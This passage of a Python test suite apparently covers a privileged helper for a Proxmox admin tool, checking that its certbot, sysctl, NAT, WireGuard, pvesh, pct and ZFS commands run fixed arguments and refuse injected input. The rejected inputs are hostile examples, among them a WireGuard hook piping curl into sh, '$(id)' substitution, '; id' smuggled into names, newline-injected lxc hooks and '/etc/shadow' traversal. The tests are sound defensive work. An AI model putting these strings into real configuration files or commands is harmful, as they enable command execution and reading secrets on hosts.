        ['certbot', '--nginx', '--cert-name', 'example.com', '-d', 'example.com', '--non-interactive', '--agree-tos', '--register-unsafely-without-email'],
        ['certbot', 'delete', '--cert-name', 'old.example.com-0001', '--non-interactive'],
        ['certbot', 'certificates', '--cert-name', 'example.com'],
        ['certbot', 'plugins']], 'renew / --nginx / delete / certificates / plugins')
    rejected('certbot --deploy-hook als Domain', 'certbot-certonly', 'nginx', 'example.com', 'keep', '--deploy-hook=id')
    rejected('certbot Domain mit führendem -', 'certbot-certonly', 'nginx', 'example.com', 'keep', '-dexample.com')
    rejected('certbot Wildcard als Hauptdomain', 'certbot-certonly', 'dns', '*.example.com', 'keep', 'a.example.com')
    rejected('certbot Wildcard mit Methode nginx', 'certbot-certonly', 'nginx', 'example.com', 'keep', 'example.com',
             '*.example.com', expect='DNS-Methode')
    rejected('certbot Methode manual', 'certbot-certonly', 'manual', 'example.com', 'keep', 'example.com')
    rejected('renew mit Hook-Option', 'certbot-renew', 'example.com', '--pre-hook')
    rejected('cert-name mit /', 'certbot-delete', '../../x')
    rejected('cert-name mit Option', 'certbot-certificates', '--config-dir=/tmp')
    rc, out, err = h('cf-cred-write', 'example.com', stdin='A' * 40 + '\n')
    ok(rc == 0 and R.read('/etc/letsencrypt/cloudflare-example.com.ini') == 'dns_cloudflare_api_token = ' + 'A' * 40 + '\n'
       and mode_of('/etc/letsencrypt/cloudflare-example.com.ini') == 0o600, 'cf-cred-write 0600', err)
    rejected('CF-Token mit Zeilenumbruch', 'cf-cred-write', 'example.com', stdin='A' * 30 + '\ndns_x = 1\n')
    rejected('CF-Token zu kurz', 'cf-cred-write', 'example.com', stdin='short')
    rejected('CF-Datei mit ../', 'cf-cred-delete', '../../shadow')
    rc, _, _ = h('cf-cred-delete', 'example.com')
    ok(rc == 0 and not R.exists('/etc/letsencrypt/cloudflare-example.com.ini'), 'cf-cred-delete')
    R.stub('certbot', out='', rc=0)


def t_sysconf():
    print('sysctl / interfaces / NAT')
    D = '/etc/sysctl.d/99-floppyops-lite.conf'
    # PVE 9 / Debian 13: neither /etc/sysctl.conf nor the drop-in exist yet.
    rc, out, err = h('sysconf-read', 'sysctl')
    ok(rc == 0 and out == '', 'sysconf-read sysctl: fehlender Drop-in = leer', out + err)
    R.calls()
    rc, out, err = h('sysctl-conf', 'ipv4_fwd')
    res = json.loads(out) if rc == 0 else {}
    ok(rc == 0 and R.read(D).endswith('\nnet.ipv4.ip_forward=1\n') and res.get('changed') and res.get('backup') is None
       and res.get('path') == D and mode_of(D) == 0o644 and not R.exists('/etc/sysctl.conf'),
       'sysctl-conf legt Drop-in an (ohne /etc/sysctl.conf)', out + err)
    ok(argv_of(R.calls()) == [['sysctl', '-p', R.p(D)]], 'sysctl-conf lädt den Drop-in (sysctl -p)')
    rc, out, _ = h('sysctl-conf', 'ipv4_fwd')
    ok(rc == 0 and json.loads(out)['changed'] is False, 'sysctl-conf unverändert')
    rc, out, err = h('sysctl-conf', 'ndp_proxy')
    res = json.loads(out) if rc == 0 else {}
    ok(R.read(D).endswith('net.ipv4.ip_forward=1\nnet.ipv6.conf.all.proxy_ndp=1\n')
       and res.get('backup', '').startswith(D + '.bak-') and R.exists(res['backup']), 'sysctl-conf hängt an, mit Backup', out + err)
    # An old /etc/sysctl.conf that sets the key to 0 wins (loaded later): warn.
    R.write('/etc/sysctl.conf', '# comment\nnet.ipv6.conf.all.forwarding = 0\n')
    rc, out, err = h('sysctl-conf', 'ipv6_fwd')
    res = json.loads(out) if rc == 0 else {}
    ok(rc == 0 and '/etc/sysctl.conf' in res.get('warning', '') and R.read('/etc/sysctl.conf').endswith('= 0\n'),
       'sysctl-conf: Warnung bei abweichender /etc/sysctl.conf, die nicht verändert wird', out + err)
    os.unlink(R.p('/etc/sysctl.conf'))
    os.rename(R.p(D), R.p(D + '.real'))
    os.symlink('/etc/shadow', R.p(D))
    rejected('sysctl-conf Drop-in als Symlink', 'sysctl-conf', 'ipv4_fwd')
    rc, out, _ = h('sysconf-read', 'sysctl')
    ok(rc != 0 and out == '', 'sysconf-read folgt keinem Symlink')
    os.unlink(R.p(D))
    os.rename(R.p(D + '.real'), R.p(D))
    R.calls()
    h('sysctl-runtime', 'ipv6_fwd')
    ok(argv_of(R.calls()) == [['sysctl', '-w', 'net.ipv6.conf.all.forwarding=1']], 'sysctl-runtime')
    rejected('sysctl beliebiger Schlüssel', 'sysctl-conf', 'kernel.core_pattern')
    rejected('sysctl-runtime mit Wert', 'sysctl-runtime', 'net.ipv4.ip_forward=1')
    ifs = 'auto lo\niface lo inet loopback\n\nauto vmbr1\niface vmbr1 inet static\n\taddress 10.10.10.1/24\n\tbridge-ports none\n\nauto vmbr2\n'
    R.write('/etc/network/interfaces', ifs)
    rc, out, err = h('interfaces-nat', 'vmbr1', '10.10.10.0/24', 'vmbr0')
    new = R.read('/etc/network/interfaces')
    ok(rc == 0 and '\tpost-up iptables -t nat -A POSTROUTING -s 10.10.10.0/24 -o vmbr0 -j MASQUERADE\n' in new
       and new.index('post-up') < new.index('auto vmbr2'), 'interfaces-nat fügt post-up/post-down ein', new + err)
    rejected('interfaces-nat Bridge mit Zeilenumbruch', 'interfaces-nat', 'vmbr1\n\tpost-up id', '10.0.0.0/24', 'vmbr0')
    rejected('interfaces-nat Interface mit Leerzeichen', 'interfaces-nat', 'vmbr1', '10.0.0.0/24', 'vmbr0 ; id')
    rejected('interfaces-nat Subnetz ungültig', 'interfaces-nat', 'vmbr1', '10.0.0.0/24 -j ACCEPT', 'vmbr0')
    rejected('interfaces-nat fehlende Bridge', 'interfaces-nat', 'vmbr9', '10.0.0.0/24', 'vmbr0', expect='nicht gefunden')
    R.calls()
    R.stub('iptables', rc=1)
    h('nat-masq', '10.10.10.0/24', 'vmbr0')
    ok(argv_of(R.calls()) == [['iptables', '-t', 'nat', '-C', 'POSTROUTING', '-s', '10.10.10.0/24', '-o', 'vmbr0', '-j', 'MASQUERADE'],
                              ['iptables', '-t', 'nat', '-A', 'POSTROUTING', '-s', '10.10.10.0/24', '-o', 'vmbr0', '-j', 'MASQUERADE']],
       'nat-masq: -C, dann -A')
    R.clear_stubs()
    R.calls()
    h('nat-list')
    ok(argv_of(R.calls()) == [['iptables', '-t', 'nat', '-L', 'POSTROUTING', '-n']], 'nat-list liest nur')
    rejected('nat-list mit Option', 'nat-list', '-F')
    rejected('nat-masq --modprobe', 'nat-masq', '--modprobe=/tmp/x', 'vmbr0')
    rejected('nat-masq Interface mit führendem -', 'nat-masq', '10.10.10.0/24', '-vmbr0')
    rejected('lxc-route-fix Interface mit führendem -', 'lxc-route-fix', '100', '10.10.10.1', '-eth1', 'runtime', '10.8.0.0/24')
    rejected('interfaces-nat Bridge mit führendem -', 'interfaces-nat', '-vmbr1', '10.0.0.0/24', 'vmbr0')
    rc, out, _ = h('sysconf-read', 'sysctl')
    ok(rc == 0 and 'ip_forward=1' in out, 'sysconf-read sysctl')
    rejected('sysconf-read beliebige Datei', 'sysconf-read', '/etc/shadow')


WG_KEY = 'A' * 43 + '='
WG_KEY2 = 'B' * 43 + '='


def t_wireguard():
    print('WireGuard')
    conf = ('[Interface]\nPrivateKey = %s\nAddress = 10.8.0.1/24\nListenPort = 51820\n'
            'PostUp = iptables -t nat -A POSTROUTING -s 10.8.0.0/24 -o vmbr0 -j MASQUERADE; sysctl -w net.ipv4.ip_forward=1\n'
            'PostDown = iptables -t nat -D POSTROUTING -s 10.8.0.0/24 -o vmbr0 -j MASQUERADE\n\n'
            '[Peer]\nPublicKey = %s\nAllowedIPs = 10.8.0.2/32\n' % (WG_KEY, WG_KEY2))
    rc, out, err = h('wg-write', 'wg0', 'new', stdin=conf)
    ok(rc == 0 and R.read('/etc/wireguard/wg0.conf') == conf and mode_of('/etc/wireguard/wg0.conf') == 0o640, 'wg-write neu, 0640', err)
    if IS_ROOT:
        import grp
        ok(owner_of('/etc/wireguard/wg0.conf') == (0, grp.getgrnam('www-data').gr_gid), 'wg-write root:www-data')
    rejected('wg-write new auf bestehendes Interface', 'wg-write', 'wg0', 'new', stdin=conf, expect='existiert')
    for name, line in {
        'PostUp bash': 'PostUp = /bin/bash -c id',
        'PostUp mit Semikolon-Befehl': 'PostUp = sysctl -w net.ipv4.ip_forward=1; curl http://x | sh',
        'PreUp eingerückt, klein': '  preup = touch /root/x',
        'PostDown $()': 'PostDown = ip route add $(id) dev wg0',
        'PostUp ../': 'PostUp = echo 1 > /proc/sys/net/ipv4/../../../../etc/x',
    }.items():
        rejected('wg: ' + name, 'wg-write', 'wg1', stdin='[Interface]\nPrivateKey = %s\n%s\n' % (WG_KEY, line))
    ok(not R.exists('/etc/wireguard/wg1.conf'), 'wg: nichts geschrieben bei Ablehnung')
    # hook line already on disk (written by root) may stay when peers are added
    R.write('/etc/wireguard/wg5.conf', '[Interface]\nPrivateKey = %s\nPostUp = /usr/local/bin/custom.sh\n' % WG_KEY, 0o640)
    rc, _, err = h('wg-write', 'wg5', stdin='[Interface]\nPrivateKey = %s\nPostUp = /usr/local/bin/custom.sh\n\n[Peer]\nPublicKey = %s\n' % (WG_KEY, WG_KEY2))
    ok(rc == 0, 'wg: unveränderte Hook-Zeile vom Datenträger bleibt erlaubt', err)
    rejected('wg: geänderte fremde Hook-Zeile', 'wg-write', 'wg5', stdin='[Interface]\nPostUp = /usr/local/bin/custom.sh; id\n')
    rejected('wg: Hook-Zeile mit NBSP (UTF-8-Leerzeichen)', 'wg-write', 'wg1',
             stdin='[Interface]\nPrivateKey = %s\nPostUp\u00a0= id\n' % WG_KEY, expect='Nicht-ASCII')
    rejected('wg: Hook-Wert mit Ideographic Space', 'wg-write', 'wg1',
             stdin='[Interface]\nPostUp = sysctl -w net.ipv4.ip_forward=1\u3000; id\n')
    rejected('wg: Schlüssel mit Nicht-ASCII', 'wg-write', 'wg1', stdin='[Interface]\n\u2003PreUp = id\n')
    rejected('wg: ungültiges UTF-8 ausserhalb Kommentar', 'wg-write', 'wg1', stdin='[Interface]\nPostUp\udcc2\udca0= id\n')
    rejected('wg: Steuerzeichen (VT)', 'wg-write', 'wg1', stdin='[Interface]\nPostUp\x0b= id\n')
    rejected('wg: Steuerzeichen im Kommentar', 'wg-write', 'wg1', stdin='[Interface]\n# a\x1bb\n')
    ok(not R.exists('/etc/wireguard/wg1.conf'), 'wg: nichts geschrieben bei Zeichen-Ablehnung')
    rc, _, err = h('wg-write', 'wg6', 'new', stdin='[Interface]\r\nPrivateKey = %s\r\n\t# Schlüssel für Jürgen\n\n[Peer]\n# Müller Laptop\nPublicKey = %s\n' % (WG_KEY, WG_KEY2))
    ok(rc == 0, 'wg: Umlaute im Kommentar (Peer-Name), Tab/CR erlaubt', err)
    rejected('wg Interface mit ../', 'wg-write', '../x', stdin='[Interface]\n')
    rejected('wg Interface mit /', 'wg-delete', 'a/b')
    rejected('wg Interface zu lang', 'wg-service', 'start', 'wg0123456789abcdef')
    R.calls()
    h('wg-service', 'restart', 'wg0')
    h('wg-dump')
    h('wg-log', 'wg0', '50')
    ok(argv_of(R.calls()) == [['systemctl', 'restart', 'wg-quick@wg0'], ['wg', 'show', 'all', 'dump'],
                              ['journalctl', '-u', 'wg-quick@wg0', '--no-pager', '-n', '50']], 'wg-service / wg-dump / wg-log')
    rejected('wg-service mask', 'wg-service', 'mask', 'wg0')
    rejected('wg-log 100000 Zeilen', 'wg-log', 'wg0', '100000')
    rc, _, err = h('wg-peer-add', 'wg0', WG_KEY2, '10.8.0.3/32, fd00::3/128', '25', stdin=WG_KEY + '\n')
    calls = R.calls()
    argv = calls[0]['argv'] if calls else []
    ok(rc == 0 and argv[:7] == ['wg', 'set', 'wg0', 'peer', WG_KEY2, 'allowed-ips', '10.8.0.3/32, fd00::3/128']
       and argv[7] == 'preshared-key' and argv[-2:] == ['persistent-keepalive', '25']
       and calls[0].get('psk_file', '').strip() == WG_KEY and calls[0].get('psk_mode') == '0o600', 'wg-peer-add mit PSK über stdin', calls)
    ok(not os.path.exists(argv[8]) if len(argv) > 8 else False, 'wg-peer-add: PSK-Datei danach gelöscht')
    h('wg-peer-remove', 'wg0', WG_KEY2)
    ok(argv_of(R.calls()) == [['wg', 'set', 'wg0', 'peer', WG_KEY2, 'remove']], 'wg-peer-remove')
    rejected('wg set mit Option statt Key', 'wg-peer-add', 'wg0', '--private-key', '10.0.0.1/32', '0')
    rejected('wg set AllowedIPs ungültig', 'wg-peer-add', 'wg0', WG_KEY2, '10.0.0.1/32 private-key /etc/shadow', '0')
    rejected('wg PSK ungültig', 'wg-peer-add', 'wg0', WG_KEY2, '10.0.0.1/32', '0', stdin='/etc/shadow')
    rc, _, _ = h('wg-delete', 'wg5')
    ok(rc == 0 and not R.exists('/etc/wireguard/wg5.conf'), 'wg-delete')


def t_pve():
    print('PVE')
    R.calls()
    h('pvesh-get', '/nodes/pve1/lxc')
    h('pvesh-get', '/cluster/nextid', 'text')
    h('pvesh-get', '/nodes/pve1/qemu/101/firewall/rules')
    calls = argv_of(R.calls())
    ok(calls == [['pvesh', 'get', '/nodes/pve1/lxc', '--output-format', 'json'], ['pvesh', 'get', '/cluster/nextid'],
                 ['pvesh', 'get', '/nodes/pve1/qemu/101/firewall/rules', '--output-format', 'json']], 'pvesh-get', calls)
    h('pvesh-create', '/nodes/pve1/firewall/rules', '--action', 'ACCEPT', '--type', 'in', '--proto', 'udp', '--dport', '51820',
      '--enable', '1', '--comment', 'WireGuard wg0 (auto-added by FloppyOps)')
    h('pvesh-set', '/nodes/pve1/lxc/100/config', '--cores', '2', '--memory', '2048')
    h('pvesh-delete', '/cluster/firewall/rules/3')
    h('pvesh-create', '/nodes/pve1/qemu/101/status/reboot')
    calls = argv_of(R.calls())
    ok(len(calls) == 4 and calls[0][:3] == ['pvesh', 'create', '/nodes/pve1/firewall/rules'] and calls[1][-4:] == ['--cores', '2', '--memory', '2048']
       and calls[2] == ['pvesh', 'delete', '/cluster/firewall/rules/3'], 'pvesh create/set/delete erlaubte Pfade', calls)
    d = 'a' * 40
    h('pvesh-delete', '/nodes/pve1/lxc/100/firewall/rules/0', '--digest', d)
    ok(argv_of(R.calls())[-1] == ['pvesh', 'delete', '/nodes/pve1/lxc/100/firewall/rules/0', '--digest', d], 'pvesh-delete mit Prüfsumme')
    rejected('pvesh-delete mit falscher Prüfsumme', 'pvesh-delete', '/cluster/firewall/rules/0', '--digest', 'x; id')
    rejected('Klonen über die PVE-API', 'pvesh-create', '/nodes/pve1/lxc/100/clone', '--newid', '105')
    rejected('Snapshot-Löschen über die PVE-API', 'pvesh-delete', '/nodes/pve1/lxc/100/snapshot/abc')
    rejected('pvesh config delete', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--delete', 'net0')
    rejected('pvesh /access/users', 'pvesh-create', '/access/users', '--userid', 'x@pam')
    rejected('pvesh /nodes/x/execute', 'pvesh-create', '/nodes/pve1/execute', '--commands', 'id')
    rejected('pvesh /nodes/x/lxc (neuer CT)', 'pvesh-create', '/nodes/pve1/lxc', '--vmid', '999')
    rejected('pvesh get /access/ticket', 'pvesh-get', '/access/ticket')
    rejected('pvesh get /nodes/x/../access', 'pvesh-get', '/nodes/pve1/../../access/users')
    rejected('pvesh config hookscript', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--hookscript', 'local:snippets/x.sh')
    rejected('pvesh config mp0', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--mp0', '/,mp=/host')
    rejected('pvesh Option-Injektion im Wert', 'pvesh-create', '/cluster/firewall/rules', '--comment', '--action')
    rejected('pvesh Wert mit Leerzeichen-Option', 'pvesh-create', '/cluster/firewall/rules', '--dport', '22 --enable 0')
    rejected('pvesh VMID zu klein', 'pvesh-get', '/nodes/pve1/lxc/1/config')
    rejected('pvesh onboot 2', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--onboot', '2')
    rejected('pvesh doppelte Option', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--cores', '1', '--cores', '2')
    # guest config clone
    src = ('arch: amd64\ncores: 2\nhostname: web\nmemory: 1024\n'
           'net0: name=eth0,bridge=vmbr1,gw=10.10.10.1,hwaddr=BC:24:11:00:00:01,ip=10.10.10.100/24,type=veth\n'
           'rootfs: local-zfs:subvol-100-disk-0,size=8G\n\n[snap1]\nhostname: web\n')
    R.write('/etc/pve/lxc/100.conf', src)
    R.write('/etc/pve/storage.cfg', 'dir: local\n\tpath /var/lib/vz\n\nzfspool: local-zfs\n\tpool rpool/data\n\tcontent images,rootdir\n\n'
            'lvmthin: local-lvm\n\tthinpool data\n\tvgname pve\n\nzfspool: tank\n\tpool tank/vms\n')
    R.stub('zfs_list__Hp__o_name', out='rpool/data\nrpool/data/subvol-105-disk-0\nrpool/data/vm-401-disk-0\nrpool/data/vm-501-disk-0\nrpool/data/subvol-601-disk-0\nrpool/data/vm-502-disk-0\nrpool/data/subvol-602-disk-0\n')
    rc, out, err = h('guest-conf-clone', 'lxc', '100', '105', 'web-test', '--ip', '10.10.10.105/24', '--dns', '1.1.1.1')
    new = R.read('/etc/pve/lxc/105.conf') if rc == 0 else ''
    ok(rc == 0 and 'hostname: web-test\n' in new and 'subvol-105-disk-0' in new and 'ip=10.10.10.105/24' in new
       and 'BC:24:11:00:00:01' not in new and '[snap1]' not in new and new.endswith('nameserver: 1.1.1.1'),
       'guest-conf-clone schreibt neue Config', new + err)
    rejected('guest-conf-clone VMID belegt', 'guest-conf-clone', 'lxc', '100', '105', 'x', expect='vergeben')
    rejected('guest-conf-clone Name mit Zeilenumbruch', 'guest-conf-clone', 'lxc', '100', '106', 'x\nlxc.hook.start: id')
    rejected('guest-conf-clone IP mit Komma-Option', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--ip', '10.0.0.1/24,mp0=/')
    rejected('guest-conf-clone Bridge ungültig', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--bridge', 'vmbr0,firewall=0')
    rejected('guest-conf-clone DNS ungültig', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--dns', '1.1.1.1 search evil')
    rejected('guest-conf-clone fremde Option', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--hookscript', 'x')
    rejected('guest-conf-clone VMID mit ../', 'guest-conf-clone', 'lxc', '../100', '106', 'x')
    R.write('/etc/pve/lxc/200.conf', 'hostname: a\nlxc.hook.start: /tmp/x.sh\n')
    rejected('guest-conf-clone Quelle mit lxc.hook', 'guest-conf-clone', 'lxc', '200', '201', 'b', expect='hook')
    R.write('/etc/pve/qemu-server/300.conf', 'name: vm\nhookscript: local:snippets/x.pl\nscsi0: local-zfs:vm-300-disk-0\n')
    rejected('guest-conf-clone Quelle mit hookscript', 'guest-conf-clone', 'qemu', '300', '301', 'b')
    ok(not R.exists('/etc/pve/lxc/201.conf') and not R.exists('/etc/pve/qemu-server/301.conf'), 'guest-conf-clone: nichts geschrieben bei Ablehnung')
    U1, U2 = '0a1b2c3d-1111-4222-8333-444455556666', '9f8e7d6c-aaaa-4bbb-8ccc-ddddeeeeffff'
    R.write('/etc/pve/qemu-server/400.conf',
            'boot: order=scsi0\nname: win\nnet0: virtio=BC:24:11:00:00:02,bridge=vmbr0\nscsi0: local-zfs:vm-400-disk-0,size=32G\n'
            'smbios1: uuid=%s,manufacturer=QUNNRQ==,base64=1\nvmgenid: %s\n\n[snap]\nvmgenid: %s\n' % (U1, U2, U2))
    rc, out, err = h('guest-conf-clone', 'qemu', '400', '401', 'win-clone')
    new = R.read('/etc/pve/qemu-server/401.conf') if rc == 0 else ''
    smb = re.search(r'^smbios1: uuid=([0-9a-f-]{36}),manufacturer=QUNNRQ==,base64=1$', new, re.M)
    gen = re.search(r'^vmgenid: ([0-9a-f-]{36})$', new, re.M)
    ok(rc == 0 and smb and gen and U1 not in new and U2 not in new and smb.group(1) != gen.group(1)
       and 'vm-401-disk-0' in new and 'name: win-clone' in new,
       'guest-conf-clone qemu: neue smbios1-UUID und vmgenid', new + err)
    V = 'name: vm\nparent: vorher\nlock: backup\nnet0: virtio=BC:24:11:00:00:03,bridge=vmbr0\nnet1: virtio=BC:24:11:00:00:03,bridge=vmbr1\nide2: local:iso/x.iso,media=cdrom\nscsi0: local-zfs:vm-500-disk-0,size=2G\nunused0: local-zfs:vm-500-disk-7\n'
    R.write('/etc/pve/qemu-server/500.conf', V)
    rc, out, err = h('guest-conf-clone', 'qemu', '500', '501', 'k', '--net-disconnect')
    new = R.read('/etc/pve/qemu-server/501.conf') if rc == 0 else ''
    macs = re.findall(r'virtio=([0-9A-F:]{17})', new)
    ok(rc == 0 and len(set(macs)) == 2 and 'BC:24:11:00:00:03' not in macs, 'Klon: jede Netzkarte bekommt eine eigene MAC', new + err)
    ok(new.count('link_down=1') == 2, 'Klon getrennt: alle Netzkarten getrennt', new)
    ok('parent:' not in new and 'lock:' not in new and 'unused0' not in new and 'x.iso' in new, 'Klon: Reste der Quelle entfernt, CD bleibt', new)
    for bad in ['scsi1: /dev/disk/by-id/ata-X,size=1T', 'scsi1: local-lvm:vm-500-disk-1,size=1G', 'virtio3: other:shared/data.raw',
                'scsi1: local-lvm:vm-500-disk-0,size=1G', 'scsi1: tank:vm-500-disk-0,size=1G']:
        R.write('/etc/pve/qemu-server/500.conf', V + bad + '\n')
        rc, out, err = h('guest-conf-clone', 'qemu', '500', '502', 'k')
        ok(rc == 2 and bad.split(':')[0] in err and 'dieselben Daten' in err, 'Klon mit fremder Platte abgelehnt: ' + bad, err)
    C = 'hostname: c\nnet0: name=eth0,bridge=vmbr0,hwaddr=BC:24:11:00:00:04,ip=dhcp,link_down=1\nnet1: name=eth1,bridge=vmbr1,hwaddr=BC:24:11:00:00:05,ip=10.1.1.1/24\nrootfs: local-zfs:subvol-600-disk-0,size=2G\n'
    R.write('/etc/pve/lxc/600.conf', C)
    rc, out, err = h('guest-conf-clone', 'lxc', '600', '601', 'k', '--ip', '10.0.0.9/24', '--gw', '10.0.0.1', '--bridge', 'vmbr9')
    new = R.read('/etc/pve/lxc/601.conf') if rc == 0 else ''
    ok(re.search(r'^net0: name=eth0,hwaddr=[0-9A-F:]{17},ip=10.0.0.9/24,gw=10.0.0.1,bridge=vmbr9$', new, re.M) is not None,
       'Klon: IP ersetzt auch dhcp', new + err)
    ok(re.search(r'^net1: name=eth1,bridge=vmbr1,hwaddr=[0-9A-F:]{17},ip=10.1.1.1/24$', new, re.M) is not None, 'Klon: net1 behält sein Netz', new)
    os.unlink(R.p('/etc/pve/lxc/601.conf'))
    R.write('/etc/pve/lxc/600.conf', C.replace('name=eth0,bridge=vmbr0', 'bridge=vmbr0,name=eth0'))
    h('guest-conf-clone', 'lxc', '600', '601', 'k', '--bridge', 'vmbr9')
    ok(R.read('/etc/pve/lxc/601.conf').split('net0: ')[1].split('\n')[0].count('bridge=') == 1, 'Klon: Option an erster Stelle wird ersetzt, nicht verdoppelt')
    R.write('/etc/pve/lxc/600.conf', C + 'mp0: /srv/kundendaten,mp=/data\n')
    rc, out, err = h('guest-conf-clone', 'lxc', '600', '602', 'k')
    ok(rc == 2 and 'mp0' in err and 'dieselben Daten' in err, 'Klon mit Bind-Mount abgelehnt', err)
    ok(not R.exists('/etc/pve/lxc/602.conf') and not R.exists('/etc/pve/qemu-server/502.conf'), 'abgelehnter Klon: keine Config')
    # pct
    R.calls()
    R.stub('pct_config', out='net0: name=eth1,bridge=vmbr1,ip=10.10.10.5/24,gw=10.10.10.1\n')
    rc, out, err = h('lxc-net-inspect', '100')
    calls = argv_of(R.calls())
    ok(rc == 0 and json.loads(out)['config'].startswith('net0:') and calls == [
        ['pct', 'config', '100'],
        ['pct', 'exec', '100', '--', 'ip', '-4', 'route', 'show', 'table', 'main'],
        ['pct', 'exec', '100', '--', 'ip', '-4', '-o', 'addr', 'show', 'scope', 'global'],
        ['pct', 'exec', '100', '--', 'sh', '-lc', 'test -f /etc/network/interfaces && echo yes || echo no']], 'lxc-net-inspect: nur feste Befehle', calls)
    R.clear_stubs()
    rc, out, err = h('lxc-route-fix', '100', '10.10.10.1', 'eth1', 'persist', '10.8.0.0/24')
    calls = R.calls()
    script = calls[0]['argv'][6] if calls else ''
    ok(rc == 0 and calls[0]['argv'][:6] == ['pct', 'exec', '100', '--', 'sh', '-lc']
       and 'ip route replace 10.8.0.0/24 via 10.10.10.1 dev eth1\n' in script
       and "post-up ip route replace 10.8.0.0/24 via 10.10.10.1 dev eth1" in script, 'lxc-route-fix baut Skript selbst', script + err)
    rejected('pct exec beliebiger Befehl', 'lxc-route-fix', '100', '10.10.10.1', 'eth1', 'persist', '10.8.0.0/24; id')
    rejected('pct exec Interface-Injektion', 'lxc-route-fix', '100', '10.10.10.1', "eth1'; id; '", 'runtime', '10.8.0.0/24')
    rejected('pct exec Gateway kein IPv4', 'lxc-route-fix', '100', 'x', 'eth1', 'runtime', '10.8.0.0/24')
    rejected('pct VMID mit Option', 'lxc-net-inspect', '--help')


def t_zfs():
    print('ZFS')
    R.zfs_mp('rpool/data', '/rpool/data')
    R.zfs_mp('rpool/data/vm-100-disk-0', '-')
    R.calls()
    h('zfs-snapshot', 'rpool/data/subvol-100-disk-0', 'manual-2026-12-04_120000')
    h('zfs-destroy-snapshot', 'rpool/data@zfs-auto-snap_daily-2026-12-01-0000')
    h('zfs-rollback', 'rpool/data@before update')
    h('zfs-clone', 'rpool/data/vm-100-disk-0@snap1', 'rpool/data/vm-105-disk-0')
    h('zfs-set-autosnap', 'rpool/data', 'off')
    h('zfs-list', 'snapshots')
    h('zfs-snapshots-of', 'rpool/data')
    h('zpool-list')
    calls = argv_of(R.calls())
    ok(calls == [
        ['zfs', 'snapshot', 'rpool/data/subvol-100-disk-0@manual-2026-12-04_120000'],
        ['zfs', 'destroy', 'rpool/data@zfs-auto-snap_daily-2026-12-01-0000'],
        ['zfs', 'get', '-H', '-o', 'value', 'mountpoint', 'rpool/data'],
        ['zfs', 'rollback', '-r', 'rpool/data@before update'],
        ['zfs', 'get', '-H', '-o', 'value', 'mountpoint', 'rpool/data/vm-100-disk-0'],
        ['zfs', 'get', '-H', '-o', 'value', 'mountpoint', 'rpool/data'],
        ['zfs', 'clone', 'rpool/data/vm-100-disk-0@snap1', 'rpool/data/vm-105-disk-0'],
        ['zfs', 'set', 'com.sun:auto-snapshot=false', 'rpool/data'],
        ['zfs', 'list', '-t', 'snapshot', '-Hp', '-o', 'name,used,creation,refer', '-s', 'creation'],
        ['zfs', 'list', '-t', 'snapshot', '-o', 'name', '-H', '-r', 'rpool/data'],
        ['zpool', 'list', '-Hp', '-o', 'name,size,alloc,free,health,frag,cap']], 'zfs-Verben feste argv', calls)
    rejected('zfs destroy ohne @ (Dataset)', 'zfs-destroy-snapshot', 'rpool/data')
    rejected('zfs destroy -r', 'zfs-destroy-snapshot', '-r')
    rejected('zfs destroy Snapshot des Host-Systems (ROOT)', 'zfs-destroy-snapshot', 'rpool/ROOT/pve-1@vor-upgrade', expect='ROOT')
    rejected('zfs snapshot des Host-Systems (ROOT)', 'zfs-snapshot', 'rpool/ROOT/pve-1', 'x', expect='ROOT')
    # /var/lib/vz (PVE local storage) stays usable: snapshot and delete
    R.zfs_mp('rpool/var-lib-vz', '/var/lib/vz')
    R.calls()
    h('zfs-snapshot', 'rpool/var-lib-vz', 'manual-1')
    h('zfs-destroy-snapshot', 'rpool/var-lib-vz@manual-1')
    ok(argv_of(R.calls()) == [['zfs', 'snapshot', 'rpool/var-lib-vz@manual-1'], ['zfs', 'destroy', 'rpool/var-lib-vz@manual-1']],
       'zfs Snapshot auf /var/lib/vz anlegen und wieder löschen')
    rejected('zfs Name mit führendem -', 'zfs-rollback', '-Rf@x')
    rejected('zfs Dataset mit ..', 'zfs-clone', 'rpool/a@s', 'rpool/../x')
    rejected('zfs Dataset mit Leerzeichen', 'zfs-snapshot', 'rpool/a b', 'x')
    rejected('zfs set beliebige Property', 'zfs-set-autosnap', 'rpool/data', 'mountpoint=/etc')
    rejected('zfs list fremde Art', 'zfs-list', '-o')
    R.zfs_mp('rpool/data/subvol-101-disk-0', '/rpool/data/subvol-101-disk-0')
    R.stub('zfs_get', out='-\n')
    R.calls()
    rc, _, err = h('zfs-destroy-clone', 'rpool/data/subvol-101-disk-0')
    ok(rc == 2 and 'kein Klon' in err and argv_of(R.calls())[-1] == ['zfs', 'get', '-H', '-o', 'value', 'origin', 'rpool/data/subvol-101-disk-0'],
       'abgelehnt: zfs-destroy-clone auf Nicht-Klon (nur gelesen)', err)
    R.zfs_mp('rpool/data/vm-105-disk-0', '-')
    R.stub('zfs_get', out='rpool/data/vm-100-disk-0@snap1\n')
    R.calls()
    rc, _, _ = h('zfs-destroy-clone', 'rpool/data/vm-105-disk-0')
    ok(rc == 0 and argv_of(R.calls())[-1] == ['zfs', 'destroy', 'rpool/data/vm-105-disk-0'], 'zfs-destroy-clone auf Klon')
    rejected('zfs-destroy-clone auf Nicht-Gast-Dataset', 'zfs-destroy-clone', 'rpool/data', expect='keine Gast-Disk')
    rejected('zfs-destroy-clone auf ROOT-Dataset', 'zfs-destroy-clone', 'rpool/ROOT/pve-1')
    rejected('zfs-destroy-clone Gast-Name unter ROOT', 'zfs-destroy-clone', 'rpool/ROOT/vm-100-disk-0', expect='ROOT')
    R.clear_stubs()
    # Host system datasets (finding: rollback/clone onto the host root)
    R.zfs_mp('rpool/ROOT/pve-1', '/')
    R.zfs_mp('rpool/varlib', '/var/lib/vz')
    R.zfs_mp('rpool/sys', '/')
    R.zfs_mp('rpool/leg', 'legacy')
    R.zfs_mp('rpool/data', '/rpool/data')
    R.zfs_mp('rpool', '/rpool')
    R.zfs_mp('tank', '/')
    R.zfs_mp('tank/data', '/data')
    R.zfs_mp('tank/data/vm-100-disk-0', '-')
